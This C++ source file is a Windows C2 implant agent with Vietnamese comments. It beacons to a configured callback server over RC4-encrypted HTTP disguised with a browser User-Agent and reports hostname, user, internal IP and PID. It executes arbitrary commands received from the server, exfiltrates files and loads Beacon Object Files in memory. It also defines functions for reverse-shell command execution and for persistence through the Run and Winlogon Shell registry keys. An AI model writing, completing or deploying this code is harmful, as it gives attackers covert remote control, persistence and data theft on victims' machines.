#define _WIN32_WINNT 0x0601
#include <winsock2.h>
#include <windows.h>
#include <lmcons.h>
#include <direct.h>
#include <ws2tcpip.h>
#include "config.h"
#include <iostream>
#include <filesystem>
#include <ctime>
#include "json.hpp"
#include "crypt.h"
#include <cstdio>
#include <fstream>
// #include <gdiplus.h>
#include <thread>
#pragma comment(lib, "Ws2_32.lib")
// #pragma comment(lib, "gdiplus.lib")
namespace fs = std::filesystem;
using namespace std;
using json = nlohmann::json;
#include <psapi.h> 
#include "main.h"
#include "download.h"
#include "BeaconPacker.h"
#include "BofLoader.h"
#define BUFFER_SIZE 25*1024*1024

std::string generate_random_string(int length);

bool first_time = true;
bool should_terminate = false;
string enc_key = generate_random_string(32);
Downloader *downloader = new Downloader(0x49000);

// using namespace Gdiplus;



// int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
//     UINT num = 0, size = 0;
//     GetImageEncodersSize(&num, &size);
//     if (size == 0) return -1;
    
//     ImageCodecInfo* pImageCodecInfo = (ImageCodecInfo*)(malloc(size));
//     if (pImageCodecInfo == NULL) return -1;
    
//     GetImageEncoders(num, size, pImageCodecInfo);
//     for (UINT j = 0; j < num; ++j) {
//         if (wcscmp(pImageCodecInfo[j].MimeType, format) == 0) {
//             *pClsid = pImageCodecInfo[j].Clsid;
//             free(pImageCodecInfo);
//             return j;
//         }
//     }
//     free(pImageCodecInfo);
//     return -1;
// }

// std::string CaptureScreenToJpeg() {
//     std::string imgString = "";
    
//     GdiplusStartupInput gdiplusStartupInput;
//     ULONG_PTR gdiplusToken;
//     Status gdiStatus = GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);
//     if (gdiStatus != Ok) {
//         std::cerr << "Loi: Khong the khoi tao GDI+!" << std::endl;
//         return "";
//     }

//     int width = GetSystemMetrics(SM_CXSCREEN);
//     int height = GetSystemMetrics(SM_CYSCREEN);

//     HDC hdcScreen = GetDC(NULL);
//     if (!hdcScreen) {
//         GdiplusShutdown(gdiplusToken);
//         return "";
//     }
    
//     HDC hdcMem = CreateCompatibleDC(hdcScreen);
//     HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, width, height);
    
//     if (!hdcMem || !hBitmap) {
//         if (hBitmap) DeleteObject(hBitmap);
//         if (hdcMem) DeleteDC(hdcMem);
//         ReleaseDC(NULL, hdcScreen);
//         GdiplusShutdown(gdiplusToken);
//         return "";
//     }

//     HGDIOBJ hOld = SelectObject(hdcMem, hBitmap);
//     BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY);

//     // 2. Kiểm tra việc tạo đối tượng Bitmap
//     Bitmap* bmp = new Bitmap(hBitmap, NULL);
//     if (bmp && bmp->GetLastStatus() == Ok) {
//         CLSID clsid;
//         int encoderStatus = GetEncoderClsid(L"image/jpeg", &clsid);
        
//         if (encoderStatus != -1) {
//             IStream* pStream = NULL;
//             if (CreateStreamOnHGlobal(NULL, TRUE, &pStream) == S_OK && pStream != NULL) {
//                 if (bmp->Save(pStream, &clsid, NULL) == S_OK) {
//                     HGLOBAL hg = NULL;
//                     if (GetHGlobalFromStream(pStream, &hg) == S_OK && hg != NULL) {
//                         size_t bufSize = GlobalSize(hg);
//                         char* pData = (char*)GlobalLock(hg);
//                         if (pData) {
//                             imgString.assign(pData, bufSize); 
//                             GlobalUnlock(hg);
//                         }
//                     }
//                 }
//                 pStream->Release(); 
//             }
//         }
//         delete bmp;
//     } else {
//         if (bmp) delete bmp;
//     }

//     SelectObject(hdcMem, hOld);
//     DeleteObject(hBitmap);
//     DeleteDC(hdcMem);
//     ReleaseDC(NULL, hdcScreen);

//     GdiplusShutdown(gdiplusToken);

//     return imgString;
// }

std::string win_base64_encode(const std::string& in) {
    std::string out;
    const std::string b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int val = 0, valb = -6;
    for (unsigned char c : in) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            out.push_back(b64[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) out.push_back(b64[((val << 8) >> (valb + 8)) & 0x3F]);
    while (out.size() % 4) out.push_back('=');
    return out;
}

string base64_decode(const string& in) {
    string out;
    vector<int> T(256, -1);
    for (int i = 0; i < 64; i++) T["ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[i]] = i;

    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (T[c] == -1) continue;
        val = (val << 6) + T[c];
        valb += 6;
        if (valb >= 0) {
            out.push_back((val >> valb) & 0xFF);
            valb -= 8;
        }
    }
    return out;
}

json cmd_upload(const json& task) {
    json result = json::array(); 
    json sub_result;

    sub_result["command"] = "upload";
    sub_result["status"] = "successful";

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"] = sub_result.dump();

    result.push_back(task_data); 

    return result;
}

// json cmd_screenshot(const json& task) {
//     json result = json::array(); 
//     json sub_result;

//     sub_result["command"] = "screenshot";
//     string bytes = CaptureScreenToJpeg();
//     string bytes_encode = win_base64_encode(bytes);
//     sub_result["bytes"] = bytes_encode;
//     json task_data;
//     task_data["task_id"] = task["task_id"];
//     task_data["output"]  = sub_result.dump();

//     result.push_back(task_data); 

//     return result;
// }


json cmd_cp(const json& task) {
    json result = json::array(); 
    json sub_result;

    std::string src = "";
    std::string dst = "";
    if (task.contains("src") && !task["src"].is_null()) {
        src = task["src"].get<std::string>();
    }
    if (task.contains("dst") && !task["dst"].is_null()) {
        dst = task["dst"].get<std::string>();
    }
    std::ifstream file(src, std::ios::binary);
    if (!file.is_open()) {
        sub_result["status"] = "error";
        sub_result["error_msg"] = "Could not open file: " + src;
    } else {
        std::string file_content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
        file.close(); 
        
        std::string encoded_content = win_base64_encode(file_content);
        
        sub_result["command"] = "cp";
        sub_result["executable"] = "copy";
        
        // Lấy tên file từ đường dẫn (Xử lý được cả dấu xẹt xuôi / và xẹt ngược \ của Windows)
        size_t last_slash = src.find_last_of("/\\");
        sub_result["file_name"] = (last_slash == std::string::npos) ? dst : dst.substr(last_slash + 1);
        
        sub_result["file_data"] = encoded_content; 
        sub_result["status"] = "success";
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"] = sub_result.dump(); 

    result.push_back(task_data); 

    return result;
}

std::string ConsoleToUTF8(const std::string& input) {
    if (input.empty()) return "";

    UINT cp = GetConsoleOutputCP();
    if (cp == 0) cp = CP_OEMCP;

    int wlen = MultiByteToWideChar(cp, 0, input.c_str(), -1, NULL, 0);
    if (wlen <= 0) return "";
    std::wstring wstr(wlen, 0);
    MultiByteToWideChar(cp, 0, input.c_str(), -1, &wstr[0], wlen);

    int ulen = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, NULL, 0, NULL, NULL);
    if (ulen <= 0) return "";
    std::string utf8str(ulen - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &utf8str[0], ulen, NULL, NULL);

    return utf8str;
}

void cmd_run(const json& task, json* result) {
    // json result = json::array();

    std::string executable = "cmd.exe /c";
    if (task.contains("executable") && !task["executable"].is_null() && !task["executable"].get<std::string>().empty()) {
        executable = task["executable"].get<std::string>();
    }

    std::string args = "";
    if (task.contains("args") && !task["args"].is_null()) {
        args = task["args"].get<std::string>();
    }

    // Ghép lệnh hoàn chỉnh và ép UTF-8 (chcp 65001) cho CMD
    std::string cmd = executable + " " + args + " 2>&1";
    if (executable.find("cmd.exe") != std::string::npos) {
        cmd = "cmd.exe /c chcp 65001 > nul && " + (args.empty() ? "" : args) + " 2>&1";
    }

    std::string raw_output;
    int exit_code = -1;

    FILE* raw_pipe = _popen(cmd.c_str(), "r");
    if (raw_pipe != nullptr) {
        std::array<char, 512> buffer;
        while (fgets(buffer.data(), buffer.size(), raw_pipe) != nullptr) {
            raw_output += buffer.data();
        }
        exit_code = _pclose(raw_pipe); // Lấy exit status và đóng pipe trong 1 lần chạy
    }

    // Chuyển đổi output thu được sang UTF-8 chuẩn
    std::string utf8_output = ConsoleToUTF8(raw_output);

    json j;
    j["command"] = task.contains("command") ? task["command"] : "run";
    j["executable"] = executable;
    j["args"] = args;
    j["stdout"] = utf8_output;
    j["exit_code"] = exit_code;

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"] = j.dump();

    result->push_back(task_data);

    // return result;
}

// json cmd_run(const json& task) {
//     json result = json::array(); // Khởi tạo JSON Array

//     std::string executable = "cmd.exe /c";
//     if (task.contains("executable") && !task["executable"].is_null() && !task["executable"].get<std::string>().empty()) {
//         executable = task["executable"].get<std::string>();
//     }

//     std::string args = "";
//     if (task.contains("args") && !task["args"].is_null()) {
//         args = task["args"].get<std::string>();
//     }

//     // Ghép lệnh hoàn chỉnh
//     std::string cmd = args.empty() ? executable : executable + " " + args;
//     cmd += " 2>&1"; 

//     std::string output;
//     int exit_code = -1;

//     {
//         FILE* raw_pipe = _popen(cmd.c_str(), "r");
//         if (raw_pipe != nullptr) {
//             // Đưa vào unique_ptr để quản lý tự động, tránh rò rỉ bộ nhớ
//             std::unique_ptr<FILE, decltype(&_pclose)> pipe(raw_pipe, _pclose);
            
//             std::array<char, 256> buffer;
//             while (fgets(buffer.data(), buffer.size(), pipe.get()) != nullptr) {
//                 output += buffer.data();
//             }
//         }
//     }
    
//     FILE* raw_pipe = _popen(cmd.c_str(), "r");
//     if (raw_pipe != nullptr) {
//         std::array<char, 256> buffer;
//         while (fgets(buffer.data(), buffer.size(), raw_pipe) != nullptr) {
//             output += buffer.data();
//         }
//         exit_code = _pclose(raw_pipe); 
//     }

//     json j;
//     j["command"] = task.contains("command") ? task["command"] : "run";
//     j["executable"] = executable;
//     j["args"] = args;
//     j["stdout"] = output;
//     j["exit_code"] = exit_code;

//     // Tạo object data chứa thông tin của task này
//     json task_data;
//     task_data["task_id"] = task["task_id"];
//     task_data["output"] = j.dump();

//     // Đẩy object này vào mảng result
//     result.push_back(task_data); 

//     return result;
// }

json cmd_revshell(const json& task) {
    json result = json::array(); // Khởi tạo JSON Array
    json sub_result;

    std::string res = "";
    string cmd = task["cmd"];
    char buffer[128];
        
    // Gộp stderr vào stdout để lấy được cả thông báo lỗi nếu gõ sai lệnh
    std::string fullCmd = cmd + " 2>&1";
    FILE* pipe = _popen(fullCmd.c_str(), "r");
    
    if (!pipe) {
        return "[-] Error.\n";
    }
    
    while (fgets(buffer, sizeof(buffer), pipe) != NULL) {
        res += buffer;
    }
    
    _pclose(pipe);

    sub_result["command"] = "revshell";
    sub_result["res"] = res;


    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result.push_back(task_data); 

    return result;
}


// void cmd_execute(const json& task, json* result) {
//     // json result = json::array(); 
//     json sub_result;

//     sub_result["command"] = "execute bof successfully";
    
//     // char cwd[MAX_PATH]; 
    
//     // if (GetCurrentDirectoryA(MAX_PATH, cwd) != 0) {
//     //     sub_result["path"] = std::string(cwd);
//     // } else {
//     //     sub_result["path"] = "unknown";
//     // }

//     json task_data;
//     task_data["task_id"] = task["task_id"];
//     task_data["output"]  = sub_result.dump();

//     result->push_back(task_data); 
//     // cout << "RESULT COMMAND: " << result->dump() << endl;
//     // return result;
// }


void cmd_pwd(const json& task, json* result) {
    // json result = json::array(); 
    json sub_result;

    sub_result["command"] = "pwd";
    
    char cwd[MAX_PATH]; 
    
    if (GetCurrentDirectoryA(MAX_PATH, cwd) != 0) {
        sub_result["path"] = std::string(cwd);
    } else {
        sub_result["path"] = "unknown";
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result->push_back(task_data); 
    // cout << "RESULT COMMAND: " << result->dump() << endl;
    // return result;
}

void cmd_download(const json& task, json* result) {
    // cout << "cmd_download called" << endl;
    // json result = json::array(); 
    json sub_result;
    string filenamestring = task["src"];
    const char* filename = filenamestring.c_str();
    string taskId = task["task_id"];
	HANDLE hFile = CreateFileA(filename, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, NULL, NULL);
	if (!hFile || hFile == INVALID_HANDLE_VALUE) {
		// outPacker->Pack32(COMMAND_ERROR);
		// outPacker->Pack32(TEB->LastErrorValue);
	}
	else {
        // cout << "Open file okk" << endl;    
		CHAR  fullPath[MAX_PATH];
		DWORD pathSize = GetFullPathNameA( filename, MAX_PATH, fullPath, NULL);
		DWORD fileSizeHigh = 0;
		DWORD fileSizeLow  = GetFileSize( hFile, &fileSizeHigh );
		ULONG64 fileSize   = ((ULONG64)fileSizeHigh << 32) | fileSizeLow;

		if (pathSize > 0) {
			DownloadData downloadData = downloader->CreateDownloadData(taskId, hFile, fileSize);
            json sub_result;

            sub_result["command"] = "download";
            sub_result["file_id"] = downloadData.fileId;
            sub_result["file_size"] = fileSize;
            sub_result["status"] = DOWNLOAD_START;
            sub_result["file_name"] = fullPath;

            json task_data;
            task_data["task_id"] = taskId;
            task_data["output"]  = sub_result.dump();

            result->push_back(task_data); 
			// outPacker->Pack32(COMMAND_DOWNLOAD);
			// outPacker->Pack32(downloadData.fileId);
			// outPacker->Pack8(DOWNLOAD_START);
			// outPacker->Pack64(downloadData.fileSize);
			// outPacker->PackBytes((PBYTE)fullPath, pathSize);
		}
		else {
			// outPacker->Pack32(COMMAND_ERROR);
			// outPacker->Pack32(TEB->LastErrorValue);
		}
	}
}

json cmd_terminate(const json& task) {
    json result = json::array(); 
    json sub_result;
    should_terminate = true;
    sub_result["command"] = "terminate";

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result.push_back(task_data); 

    return result;
}


json cmd_persis(const json& task) {
    json result = json::array();
    json sub_result;

    char cwd[MAX_PATH]; 
    
    if (GetCurrentDirectoryA(MAX_PATH, cwd) != 0) 
        sub_result["path"] = std::string(cwd);
    else
        sub_result["path"] = "unknown";

    sub_result["command"] = "persis";


    HKEY hkey = NULL;
    string exe = string(cwd) + "\\client.exe";
    LONG result_regis = RegOpenKeyEx(HKEY_CURRENT_USER, (LPCSTR)"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0 ,
    KEY_WRITE, &hkey);
    if (result_regis == ERROR_SUCCESS) {
    RegSetValueEx(hkey, (LPCSTR)"test", 0, REG_SZ, reinterpret_cast<const BYTE*>(exe.c_str()), exe.length() + 1);
    RegCloseKey(hkey);
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result.push_back(task_data); 

    return result;
}


json cmd_persis_winlogon(const json& task) {
    json result = json::array(); // Khởi tạo JSON Array
    json sub_result;

    char cwd[MAX_PATH]; 
    
    if (GetCurrentDirectoryA(MAX_PATH, cwd) != 0) 
        sub_result["path"] = std::string(cwd);
    else
        sub_result["path"] = "unknown";

    sub_result["command"] = "persis-winlogon";


    HKEY hkey = NULL;
    // shell
    const char* sh = "explorer.exe,main.exe";
    // startup
    // reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /s
    LONG res = RegOpenKeyEx(HKEY_LOCAL_MACHINE, (LPCSTR)"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", 0 , KEY_WRITE, &hkey);
    if (res == ERROR_SUCCESS) {
        // create new registry key
        RegSetValueEx(hkey, (LPCSTR)"Shell", 0, REG_SZ, (unsigned char*)sh, strlen(sh));
        RegCloseKey(hkey);
    }
    else
    {
        cout << "FAILLLLLLLLLLLLED" << endl;
    }


    // Tạo object data chứa thông tin của task
    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    // Đẩy object vào mảng result
    result.push_back(task_data); 

    return result;
}

json cmd_cd(const json& task) {
    json result = json::array(); // Khởi tạo JSON Array
    json j;
    j["command"] = "cd";

    std::string path = ".";
    if (task.contains("path") && !task["path"].is_null() && !task["path"].get<std::string>().empty()) {
        path = task["path"].get<std::string>();
    }
    if (!fs::exists(path) || !fs::is_directory(path)) {
        j["error"] = "Directory not found: " + path;
    } 
    else {
        // try {
        std::string current_directory = fs::absolute(path).string();
        
        fs::current_path(current_directory);
        
        j["path"] = current_directory;
        // } 
        // catch (const fs::filesystem_error& e) {
        //     j["error"] = e.what();
        // }
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = j.dump();

    // Đẩy object này vào mảng result
    result.push_back(task_data); 

    return result;
}

std::string generate_random_string(int length) {
    const std::string charset = "abcdef0123456789";
    std::string result;
    result.reserve(length);

    static bool seeded = false;
    if (!seeded) {
        srand(static_cast<unsigned int>(time(NULL)));
        seeded = true;
    }

    for (size_t i = 0; i < length; ++i) {
        result += charset[rand() % charset.length()];
    }

    return result;
}

std::string get_internal_ip() {
    std::string ip_address = "127.0.0.1"; // Mặc định nếu lỗi thì trả về localhost

    // 1. Khởi tạo Winsock
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return ip_address;
    }

    // 2. Lấy tên máy tính (Hostname)
    char hostname[256];
    if (gethostname(hostname, sizeof(hostname)) == SOCKET_ERROR) {
        WSACleanup();
        return ip_address;
    }

    // 3. Cấu hình bộ lọc để chỉ lấy IPv4
    struct addrinfo hints, *res = NULL;
    ZeroMemory(&hints, sizeof(hints));
    hints.ai_family = AF_INET;       // Chỉ lấy IPv4 (Muốn lấy cả IPv6 thì đổi thành AF_UNSPEC)
    hints.ai_socktype = SOCK_STREAM;

    // 4. Tra cứu thông tin địa chỉ từ Hostname
    if (getaddrinfo(hostname, NULL, &hints, &res) == 0) {
        struct addrinfo* ptr = res;
        
        // Duyệt qua danh sách các IP tìm được
        while (ptr != NULL) {
            struct sockaddr_in* sockaddr_ipv4 = (struct sockaddr_in*)ptr->ai_addr;
            
            // Chuyển đổi dữ liệu nhị phân IP thành chuỗi text (Ví dụ: 192.168.1.X)
            char ip_str[INET_ADDRSTRLEN];
            if (inet_ntop(AF_INET, &(sockaddr_ipv4->sin_addr), ip_str, INET_ADDRSTRLEN) != NULL) {
                std::string temp_ip(ip_str);
                
                // Bỏ qua địa chỉ loopback nội bộ 127.0.0.1 nếu máy có IP mạng khác
                if (temp_ip != "127.0.0.1") {
                    ip_address = temp_ip;
                    break; // Lấy cái IP hợp lệ đầu tiên (thường là mạng LAN dây hoặc Wifi)
                }
            }
            ptr = ptr->ai_next;
        }
        freeaddrinfo(res);
    }

    // 5. Dọn dẹp Winsock
    WSACleanup();
    return ip_address;
}

std::string get_process_name() {
    char buffer[MAX_PATH] = { 0 };
    
    // Lấy handle của process hiện tại
    HANDLE hProcess = GetCurrentProcess();
    
    // Lấy tên của process (module chính)
    // Tham số NULL ở vị trí thứ 2 nghĩa là lấy module base (file .exe chính)
    if (GetModuleBaseNameA(hProcess, NULL, buffer, MAX_PATH) > 0) {
        return std::string(buffer);
    }
    
    return "Unknown_Process";
}

std::string get_hostname() {
    char name[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(name);
    if (GetComputerNameA(name, &size))
        return name;
    return "unknown";
}

std::string get_username() {
    char user[UNLEN + 1];
    DWORD size = UNLEN + 1;
    if (GetUserNameA(user, &size))
        return user;
    return "unknown";
}

// std::string get_process_name() {        // }
            /* code */
        // catch(const std::exception& e)
        // {
            // std::cerr << e.what() << '\n';
            // continue;
        // }
//     char path[MAX_PATH];
//     GetModuleFileNameA(NULL, path, MAX_PATH);
//     return std::filesystem::path(path).filename().string();
// }

struct AgentConfig {
    std::string callback_host;
    std::string callback_port;
    std::string callback_path;
    std::string agent_watermark;
};


string send_request(const AgentConfig& config, string beat, const json& init, const json& results)
{
    first_time = false;
    json res;
    res["beat"] = beat;
    if (init != nullptr) res["init"] = init;
    if (results != nullptr) res["results"] = results;
    string json_body = res.dump();
    EncryptRC4(reinterpret_cast<unsigned char*>(&json_body[0]), json_body.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(enc_key.c_str())), enc_key.length());
    json_body = win_base64_encode(json_body);
    std::ostringstream http_stream;
    http_stream << "POST " << config.callback_path << " HTTP/1.1\r\n"
                << "Host: " << config.callback_host << ":" << config.callback_port << "\r\n"
                << "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36\r\n"
                << "Content-Type: application/json\r\n"
                << "Content-Length: " << json_body.length() << "\r\n"
                << "Cookie: " << enc_key << "\r\n"
                << "Connection: close\r\n\r\n" 
                << json_body;
    string http_request = http_stream.str();
    // cout << "REQUEST: \n" << http_request << endl;
    // cout << endl;
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        std::cerr << "WSAStartup thất bại!\n";
        return "";
    }

    struct addrinfo hints, *ress = NULL;
    ZeroMemory(&hints, sizeof(hints));
    hints.ai_family = AF_INET;       // IPv4
    hints.ai_socktype = SOCK_STREAM; // TCP

    if (getaddrinfo(config.callback_host.c_str(), config.callback_port.c_str(), &hints, &ress) != 0) {
        std::cerr << "Không thể giải mã Host hoặc Port!\n";
        WSACleanup();
        return "";
    }

    SOCKET connectSocket = socket(ress->ai_family, ress->ai_socktype, ress->ai_protocol);
    if (connectSocket == INVALID_SOCKET) {
        std::cerr << "Tạo socket thất bại!\n";
        freeaddrinfo(ress);
        WSACleanup();
        return "";
    }

    if (connect(connectSocket, ress->ai_addr, (int)ress->ai_addrlen) == SOCKET_ERROR) {
        std::cerr << "Kết nối tới Server thất bại!\n";
        closesocket(connectSocket);
        freeaddrinfo(ress);
        WSACleanup();
        return "";
    }

    freeaddrinfo(ress); 

    int bytesSent = send(connectSocket, http_request.c_str(), (int)http_request.length(), 0);
    if (bytesSent == SOCKET_ERROR) {
        std::cerr << "Error: Send failure: " << WSAGetLastError() << "\n";
        closesocket(connectSocket);
        return "";
    }

    // std::vector<uint8_t> encrypted_buffer;
    // char temp_buffer[8192]; 
    // int bytes_received = 0;
    
    // // 1. Nhận dữ liệu byte thô từ Socket
    // while ((bytes_received = recv(connectSocket, temp_buffer, sizeof(temp_buffer), 0)) > 0) {
    //     encrypted_buffer.insert(encrypted_buffer.end(), temp_buffer, temp_buffer + bytes_received);
    // }
    
    // if (bytes_received < 0) {
    //     perror("Recv Failure");
    // }

    // closesocket(connectSocket);
    // WSACleanup();

    // if (encrypted_buffer.empty()) {
    //     return "";
    // }

    // // TRƯỜNG HỢP B: Phía Go gửi trực tiếp []byte mã hóa RC4 (Không dùng Base64)
    // DecryptRC4(
    //     encrypted_buffer.data(), 
    //     encrypted_buffer.size(), 
    //     reinterpret_cast<const unsigned char*>(enc_key.data()), 
    //     enc_key.length()
    // );
    // cout << "RESPONSE IS: " << std::string(encrypted_buffer.begin(), encrypted_buffer.end()) << endl;

    // // 3. Trả về std::string từ mảng byte đã giải mã
    // return std::string(encrypted_buffer.begin(), encrypted_buffer.end());


    std::string response_str = "";
    char temp_buffer[8192]; 
    int bytes_received = 0;
    
    while ((bytes_received = recv(connectSocket, temp_buffer, sizeof(temp_buffer) - 1, 0)) > 0) {
        response_str.append(temp_buffer, bytes_received);
    }
    
    if (bytes_received < 0) {
        perror("Recv Failure");
    }

    closesocket(connectSocket);
    WSACleanup();
    string body = response_str.substr(response_str.find("\r\n\r\n") + 4);
    if (body.length() == 0) {
        return "";
    }
    else
    {
        // DecryptRC4(reinterpret_cast<unsigned char*>(&body[0]), body.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(enc_key.c_str())), enc_key.length());
        // cout << "BODY IS: " << body << endl;
        return body;
    }
    // cout << "RESPONSE IS: " << response_str << endl;
    // // response_str = base64_decode(response_str);
    // // DecryptRC4(reinterpret_cast<unsigned char*>(&response_str[0]), response_str.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(enc_key.c_str())), enc_key.length());
    // return response_str;
}

DWORD WINAPI main_agent(LPVOID lpParam)
{
    AgentConfig config = {
        .callback_host    = getHost(),
        .callback_port    = getPort(),
        .callback_path    = getPath(),
        .agent_watermark  = getWatermark()
    };
    string beat = config.agent_watermark + generate_random_string(10);

    int sleep_time = 3;
    int jitter_percent = 10;
    json init;
    init["hostname"] = get_hostname();
    init["username"] = get_username();
    init["internal_ip"] = get_internal_ip();
    init["process"] = get_process_name();
    init["pid"] = GetCurrentProcessId();
    init["domain"] = "";
    init["sleep"] = sleep_time;
    init["jitter"] = jitter_percent;

    while (!should_terminate)
    {
        string body = send_request(config, beat, first_time ? init : nullptr, nullptr);
        // cout << "LEn response: " << response_str.length() << endl; 
        json result = json::array(); 
        if (body.empty()){
            // cout << "Nothing from server." << endl;
        }
        else
        {
            // try
            // {
            // cout << "BODY BEFORE IS: " << body << endl;
            DecryptRC4(reinterpret_cast<unsigned char*>(&body[0]), body.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(enc_key.c_str())), enc_key.length());
            // cout << "BODY AFTER IS: " << body << endl;
            auto j = json::parse(body);
            // 2. Đi theo cấu trúc: Object -> mảng "tasks" -> phần tử đầu tiên [0] -> key "command"
            string command = j["tasks"][0]["command"];

            // cout << "Command tach duoc la: " << command << endl; 
            if (command == "pwd")
            {
                cmd_pwd(j["tasks"][0], &result);
            }
            else if (command == "run")
            {
                cmd_run(j["tasks"][0], &result);
            }
            else if (command == "download")
            {
                cmd_download(j["tasks"][0], &result);
            }
            else if (command == "execute")
            {
                string base64_content = j["tasks"][0]["bytes"];
                string decoded_bytes = base64_decode(base64_content);
                string param_content = j["tasks"][0]["param_data"];
                cout << "Before decode: " << param_content << endl;
                string param_decoded = base64_decode(param_content);
                cout << "After decode: " << param_decoded << endl;
                std::vector<uint8_t> decoded_vec(decoded_bytes.begin(), decoded_bytes.end());
                std::vector<uint8_t> param_vec(param_decoded.begin(), param_decoded.end());
                BofLoader loader;
                loader.SetOutputCallback([&j, &result](int type, const std::string& output) {
                    // std::cout << "[+][BOF Output - Type " << type << "]: " << output << std::endl;
                    json sub_result;
                    sub_result["command"] = "execute-bof";
                    // sub_result["status"] = "success"
                    sub_result["type"] = type;
                    sub_result["out"] = output;                    
                    
                    json task_data;
                    task_data["task_id"] = j["tasks"][0]["task_id"]; // Giờ đã có thể dùng 'j'
                    task_data["output"]  = sub_result.dump();

                    result.push_back(task_data);                    // Giờ đã có thể dùng 'result'
                });

                std::cout << "[*] Dang thuc thi BOF trong bo nho..." << std::endl;
                if (loader.Run(decoded_vec, "go", param_vec)) {
                    std::cout << "[+] Thuc thi BOF hoan tat thanh cong!" << std::endl;
                } else {
                    std::cerr << "[-] Co loi xa ra trong qua trinh thuc thi BOF." << std::endl;
                }
            }
            // else if (command == "cd")
            // else if (command == "cd")
            // {
                //     send_request(config, beat, nullptr, cmd_cd(j["tasks"][0]));
                // }
                // else if (command == "cp")
                // {
                    //     send_request(config, beat, nullptr, cmd_cp(j["tasks"][0]));
                    
                    // }
                    // else if (command == "screenshot")
                    // {
            //     send_request(config, beat, nullptr, cmd_screenshot(j["tasks"][0]));
            // }
            // else if (command == "revshell")
            // {
                //     send_request(config, beat, nullptr, cmd_revshell(j["tasks"][0]));
                // }
                // else if (command == "persis")
                // {
                    //     send_request(config, beat, nullptr, cmd_persis(j["tasks"][0]));
                    // }
            // else if (command == "persis-winlogon")
            // {
                //     send_request(config, beat, nullptr, cmd_persis_winlogon(j["tasks"][0]));
                // }
                // else if (command == "upload")
                // {
                    //     char cwd[MAX_PATH]; 
                    //     GetCurrentDirectoryA(MAX_PATH, cwd);
                    //     string target_dir = cwd;
                    //     target_dir += "\\uploads";
                    
                    //     string file_name = j["tasks"][0]["dst"];
                    //     string final_path = target_dir + "\\" + file_name;
                    //     string base64_content = j["tasks"][0]["bytes"];

                    //     string decoded_bytes = base64_decode(base64_content);
                    
                    //     fs::create_directories(target_dir);
                    //     ofstream outfile(final_path, ios::binary);
                    //     if (!outfile.is_open()) {
                        //         cout << "Error: Cannot create file at " << final_path << endl;
                        //     } else {
                            //         outfile.write(reinterpret_cast<const char*>(decoded_bytes.data()), decoded_bytes.size());
            //         outfile.close();

            //         cout << "Successful, file was uploaded at : " << final_path << endl;
            //         send_request(config, beat, nullptr, cmd_upload(j["tasks"][0]));
            //     }
            // }
            // else if (command == "terminate")
            // {
            //     send_request(config, beat, nullptr, cmd_terminate(j["tasks"][0]));
            // }
        }
        downloader->ProcessDownloader(&result);
        send_request(config, beat, nullptr, result);
        // }
        /* code */
        // catch(const std::exception& e)
        // {
            // std::cerr << e.what() << '\n';
            // continue;
        // }

        Sleep(sleep_time * 1000);
    }
    return 0;
}
